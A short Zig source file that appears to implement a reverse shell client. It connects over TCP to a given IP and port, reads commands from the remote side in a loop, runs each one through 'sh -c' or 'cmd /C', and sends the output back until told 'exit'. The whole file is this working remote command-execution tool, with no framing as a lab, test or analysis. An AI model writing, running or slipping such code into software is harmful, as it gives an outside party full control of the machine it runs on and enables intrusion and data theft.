const std = @import("std");
const builtin = @import("builtin");
const protocol = @import("protocol.zig");

fn execute(io: std.Io, msg: []const u8) ![]const u8 {
    const child = try std.process.run(std.heap.page_allocator, io, .{
        .argv = if (builtin.os.tag == .windows) block: {
            break :block &.{ "cmd", "/C", msg }; // for windows
        } else block: {
            break :block &.{ "sh", "-c", msg }; // for unix
        },
    });

    if (!child.term.success()) {
        return child.stderr;
    }

    return child.stdout;
}

pub fn connect(io: std.Io, ip: []const u8, port: u16) !void {
    const addr = try std.Io.net.IpAddress.parse(ip, port);
    var socket = try addr.connect(io, .{ .mode = .stream, .protocol = .tcp });
    defer socket.close(io);

    var readerBuffer: [4096]u8 = undefined;
    var reader = socket.reader(io, &readerBuffer);

    var writerBuffer: [4096]u8 = undefined;
    var writer = socket.writer(io, &writerBuffer);

    // separate buffer for message to prevent @memcpy aliasing
    var messageBuffer: [4096]u8 = undefined;

    while (true) {
        const msg = try protocol.read(&reader.interface, &messageBuffer);
        if (std.mem.eql(u8, msg, "exit")) {
            break;
        }

        const res = try execute(io, msg);
        try protocol.write(&writer.interface, res);
    }
}
